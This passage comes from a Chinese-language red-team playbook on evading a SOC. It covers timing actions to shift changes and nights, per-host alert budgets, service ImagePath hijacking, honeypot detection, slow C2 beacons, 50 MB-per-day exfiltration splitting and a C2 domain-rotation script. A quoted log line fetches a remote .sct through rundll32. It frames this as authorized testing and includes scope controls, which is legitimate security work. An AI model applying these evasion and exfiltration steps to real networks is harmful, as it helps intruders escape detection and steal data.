| SIEM 里已有完整链路 | 蓝队能复述"入口→凭据→横向→目标" | 全部手法进他们 playbook，换手法也被同类规则抓 |
| 蓝队开始封 IP 段 | C2 侧连续段被封、域名被 sinkhole | 基础设施被测绘，换域名会被被动 DNS 关联 |
| 凭据全量重置 | `net use` 全部 1326、域口令策略变更 | 立足点归零，重打等于从零开始且对方已警觉 |
| 主机被重装/下线 | 目标主机 `InstallDate` 变化、RDP/SMB 全关 | 持久化与工具全没了 |
| 主动 hunt 命中你 | 落脚目录被布监控（新文件出现即告警） | 你在被观察，之后每个动作都是喂数据 |

### 16. 反制对抗：识别"对方在钓鱼执法"
本卡线内只做识别与脱身：动作只落在在册资产上，防守方不在打击名单里。要防的是**对方把诱饵递到你手上**。
```powershell
Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct   # ① 新主机没 EDR（同段都有）
fltmc filters
net user [账号] /domain | findstr /i "上次登录 密码上次设置"                  # ② 从未登录、口令一次就中
net view \\[host]                                                              # ③ 空共享，名字 share$ / backup / it$
nslookup [IP]; whois [IP] | grep -Ei 'orgname|netname|descr'                    # ④ 反查落到安全厂商/云主机商
Get-ChildItem \\[host]\[share] -Recurse -File | Group-Object {$_.CreationTime.ToString('yyyy-MM-dd')} | Sort Count -Desc   # ⑤ 时间戳批量一致
Get-Process | Where-Object { $_.ProcessName -match 'wireshark|dumpcap|procmon|fiddler|mitmproxy|inetsim|cuckoo|volatility' } # ⑥ 有眼睛
whoami; hostname                                                               # ⑧ 用户角色与主机角色不匹配
```
【看什么】⑦ 是延迟过于一致（第 5 条同判据）。①+②+③ 的组合就是标准投喂：一台"忘了装 EDR"的机器 + 一次就中的备份账号 + 空共享。此时最优动作是不碰——记下这三条作为蓝队布防强度的情报，转向别处；继续深入等于把时间线主动交给对方。

---

## 五、对抗 SOC 的节奏
### 17. 时间分布：避开监控高峰
```powershell
tzutil /g                                                            # 先对齐目标时区
Get-WinEvent -LogName Security -MaxEvents 200 | Where-Object {$_.Id -eq 4624} | Group-Object {$_.TimeCreated.Hour} | Sort-Object Name
```
【看什么】`tzutil /g` 决定所有节奏的基准。按自己的时区算会把"深夜"打成"上午十点"，差 8 小时足够让整套节奏作废。

| 窗口 | 时段（目标本地） | 特征 | 用法 |
|---|---|---|---|
| 交接班 | 08:30–09:30、17:30–18:30 | 工单流转、告警认领真空 | 高危动作放这里 |
| 深夜 | 02:00–05:00 | 只有自动告警，无人研判 | 扫描、批量枚举 |
| 周末/节假日 | 全天 | 值班 1–2 人，只处理 P1 | 横向与凭据收集 |
| 变更窗口 | 按目标发布节奏 | 大量正常变更告警，你的动作混在里面 | 落地与持久化 |
| 避让 | 09:30–11:30、14:00–16:30 | 全员在岗，告警有人跟 | 只做只读观察 |

### 18. 噪音预算：一次操作能触发多少告警
预算按主机算，超预算就拆。

| 动作 | 常态触发条数 | 单主机可接受上限 |
|---|---|---|
| 端口扫描（`--min-rate 300`） | 1–2（IDS 阈值型） | 每主机 1 次，间隔 ≥6h |
| 凭据喷洒 | 0–1（视锁定策略） | 每账号 1 次 / 30min，单轮 ≤3 口令 |
| 落地可执行文件 | 1（AV 云查） | 每主机 ≤2 个 / 天 |
| 服务创建 | 1（7045 + EID 13） | 每主机 ≤1 次 / 天 |
| 计划任务创建 | 1（106/4698） | 每主机 ≤2 次 / 天 |
| 横向登录（新账号首登） | 1（4624 type 3） | 每主机 ≤3 次 / 天 |
| 大流量外带 | 1（NDR 阈值） | ≤50 MB / 天 / 通道 |

```cmd
:: 不用 psexec 一条打完（服务创建 + 落地 + 执行 = 3 条告警），拆成"只读 → 改已有服务 → 还原"
sc.exe qc [已有服务]
reg add "HKLM\SYSTEM\CurrentControlSet\Services\[svc]" /v ImagePath /t REG_EXPAND_SZ /d "[cmd]" /f
sc.exe start [svc] && sc.exe stop [svc]
reg add "HKLM\SYSTEM\CurrentControlSet\Services\[svc]" /v ImagePath /t REG_EXPAND_SZ /d "[原值]" /f
```
【看什么】改 `ImagePath` 只落 EID 13，创建服务落 7045 + EID 12/13，而 7045 是蓝队高优先级规则。用已有服务省掉 7045 这一条。

### 19. 告警衰减：蓝队疲劳窗口
窗口来自三类事件，全部可观察、不需制造：
```powershell
Get-Content C:\inetpub\logs\LogFiles\W3SVC1\[日志] -Tail 2000 | Select-String 'scanner|nikto|nmap|censys|shodan' | Measure-Object
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -MaxEvents 5000 | Group-Object Id | Sort-Object Count -Descending | Select-Object -First 10 Count,Name
```
【看什么】同一 `Id` 在 5000 条里占 40% 以上 = 该规则在被大量刷，蓝队对它的敏感度已衰减，此时做同类的低危动作被单独研判的概率最低。另两类窗口：外部扫描风暴（边界告警占满队列，内网动作相对权重最低）、大规模变更期（补丁日、域策略推送、SCCM/Intune 批量下发窗口，成千上万台同时出现服务创建与计划任务）。

### 20. 慢即是快：低速率 vs 高速

| 维度 | 低速率长时间 | 高速短时间 |
|---|---|---|
| 窗口 | 3–10 天 | 1–3 小时 |
| 横向速度 | 1 台 / 20–40 min | 5–10 台 / 小时 |
| beacon | 300s ± 40% jitter | 30s ± 20% jitter |
| 暴露面 | 单点暴露低，累计暴露高 | 单点暴露高，累计暴露低 |
| 适用 | 目标有成熟 SOC、有 UEBA、有人盯 | 目标只有自动告警、无人值守时段 |
| 失败代价 | 慢，来得及撤 | 一次触发全链暴露 |

```bash
# Sliver：sessions → use [id] → profile 里 interval 300、jitter 120
set sleeptime "300000"; set jitter "40"; set maxdns "200";      # CS profile 片段
nmap -Pn -sT --max-rate 50 --max-retries 1 -p 445,3389,5985 [段]
split -b 50M -d [文件] part_ && 每天只传一个 part_             # 外带分片
```
【看什么】选择依据只有两条：**有没有人在实时研判**（有人 → 低速，宁可 10 天；无人 → 高速，2 小时内结束）、**累计暴露与单点暴露哪个先到阈值**。

---

## 六、演练与实网的分界
### 21. 靶场可做 / 实网要收的十条对照

| # | 动作 | 靶场 | 实网 |
|---|---|---|---|
| 1 | 全端口扫描 | 想扫几遍扫几遍 | 只打确认开放的端口，量要小 |
| 2 | 弱口令爆破 | 字典全量跑 | 每账号 ≤3 次，先 `net accounts` 查锁定策略 |
| 3 | 服务重启/停服 | 随意 | 先算业务影响，只读优先；必须停时选维护窗口并留回滚 |
| 4 | 落地工具 | 想落几个落几个 | ≤2 个/主机，优先内存；落地物改资源段 |
| 5 | 持久化 | 越多越好 | 两条，一条用户层一条服务层，互不依赖 |
| 6 | 凭据使用 | 拿到就用 | 先看 `LastLogon`，避开活跃管理员账号（被顶下线即暴露） |
| 7 | 数据导出 | 整库拖 | 抽样 2–3 条证明可达；先算 DLP 与 NDR 阈值 |
| 8 | 内网钓鱼 | 可对同事演 | 只对在册名单，剧本与落地页先过审，附件不加密不驻留 |
| 9 | OT/工控 | 可写 PLC 寄存器 | 只读；写寄存器产生物理动作，写前先确认设备停机 |
| 10 | 清场 | 可留痕 | 恢复原状：文件删除 + 注册表还原 + 时间戳对齐 + 服务路径还原 |

### 22. 不越界的技术保障
越界在技术上只有两种形态：**发包发到不在册的资产上**，或**对在册资产做了不在册的动作**。
```bash
cat > /root/scope.txt <<'EOF'
10.20.30.0/24
app01.corp.example.com
EOF
check_scope(){ grep -qxF "$1" /root/scope.txt || { echo "OUT: $1"; exit 1; }; }   # 每个脚本开头调用
nmap -Pn -sT -iL /root/scope.txt --max-rate 50 -p [端口]                          # 扫描器层面限定目标
iptables -A INPUT -s 10.20.30.0/24 -p tcp --dport 443 -j ACCEPT                   # C2 只回连在册网段
iptables -A INPUT -p tcp --dport 443 -j DROP
```
```powershell
# 每个 payload 带唯一标记，事后按标记盘点碰过什么
Add-Content C:\ProgramData\ops.log "[OPS-$(Get-Date -f yyyyMMdd)-01] $(Get-Date -f o) $(whoami) $env:COMPUTERNAME"
```
【看什么】四类边界逐条判：**主机边界**——`ip` 不在 `scope.txt` 就不发包，云元数据（`169.254.169.254`）、共享 CDN、公共 DNS 都不在册，别拿它们验证连通性；**网段边界**——横向目标必须在册，跨到相邻段（哪怕只差一个 /24）即越界；**动作边界**——写操作（改配置、加账号、写库、停服务）对着工单的动作清单逐条核，清单外不执行；**数据边界**——只读抽样，`SELECT COUNT(*)` 看规模，超过阈值改字段级抽样。

---

## 七、失败复盘清单
### 23. "为什么失败"的四维分析框架
一条完整分析走完四维，每维落到具体遥测源与具体时刻。

| 维度 | 要回答的问题 | 证据来源 | 判定 |
|---|---|---|---|
| 暴露点 | 哪条遥测记录了我的哪个动作？ | Sysmon EID 1/3/7/8/10/11/12/13/22/25、ETW-TI、minifilter、4624/4688/7045、EDR 控制台 | 精确到"事件 ID + 字段 + 值" |
| 时机 | 为什么是那个时刻被注意到？ | 告警时间与动作时间的差值（<2min = 实时规则；数小时 = 人工 hunt） | 实时规则 / 批量关联 / 人工 hunt |
| 手法 | 这个手法为什么在这台主机上不成立？ | 防御栈清单（第 1 条）+ 该手法的已知检测面 | 手法选错 / 参数错 / 宿主错 |
| 运气 | 哪些因素与我的操作无关？ | 蓝队演练计划、外部扫描风暴、误报巧合 | 无关部分单列，不混进改进项 |

```
事件：[日期] [主机] [动作]
暴露点：Sysmon EID 1，Image=rundll32.exe，CommandLine 含 http://[域]/a.sct
时机：T+38s 触发告警（实时规则，非 hunt）
手法：走 rundll32 远程 scrobj——该主机 ASR 规则 BE9BA2D9 处于 Block 态
运气：无
根因：未查 ASR 规则就选了脚本宿主类 LOLBAS
改进：见 24-①
```
```powershell
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational';StartTime=[时间]} -MaxEvents 300 | Select-Object TimeCreated,Id,@{n='M';e={$_.Message -replace "`r`n",' ' }} | Format-Table -Wrap
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688;StartTime=[时间]} -MaxEvents 200 | Select-Object TimeCreated,@{n='Cmd';e={($_.Properties[8]).Value}} | Format-Table -Wrap
```
【看什么】两条输出的时间轴并排看。把 C2 侧记录的命令时间与目标侧事件时间对齐，**第一个出现差异的点**就是暴露点，不是最后一个。

### 24. 下次改进的三个方向
**① 把"防御栈判据"变成开打前的硬门槛**
动手前跑完第 1–4 条的命令，输出落成一份 `[主机]-defense.md`，至少写清六项：EDR 产品与版本、minifilter 清单、ASR 规则 ID 与状态、Sysmon 是否在写、WEF 是否有订阅、出网端口矩阵。六项缺一项就不进入第 9 条的手法选择。
```powershell
$out="C:\Users\<USER>\$env:COMPUTERNAME-defense.md"
@("## $env:COMPUTERNAME $(Get-Date -f o)","### AV/EDR";(Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct|Out-String),
 "### minifilter";(fltmc filters|Out-String),"### ASR";((Get-MpPreference).AttackSurfaceReductionRules_Ids -join ','),
 "### Sysmon";((Get-WinEvent -ListLog Microsoft-Windows-Sysmon/Operational -EA 0).RecordCount),
 "### WEF";(wecutil es|Out-String)) | Set-Content $out -Encoding UTF8
```

**② 把节奏量化成可执行参数，不靠感觉**
开局写死三个数：单主机告警上限（第 18 条的表）、横向速率（台/小时）、beacon 间隔与 jitter。动作超预算立刻停。参数写进 C2 profile 与脚本头部，不写在心里。

**③ 通道与身份双冗余，失效切换脚本化**
从"通道被封"到"新通道上线"的目标时限 10 分钟（第 14 条的 T+8）。提前备好备用域名（已解析、证书已签）、备用协议（HTTPS ↔ DNS）、备用身份（未登录过的账号），切换脚本预先写好，封的时候只改一个变量：
```bash
NEWHOST=$1; NEWPROTO=${2:-https}
sed -i "s/^HOST=.*/HOST=$NEWHOST/; s/^PROTO=.*/PROTO=$NEWPROTO/" /root/c2/implant.conf
systemctl restart c2-listener
echo "$(date -Is) rotate -> $NEWHOST/$NEWPROTO" >> /root/c2/rotate.log
```
【看什么】`rotate.log` 两次切换的时间差就是实际切换耗时。第一次实战往往 40 分钟以上，练到 10 分钟以内才算这条改进落地。
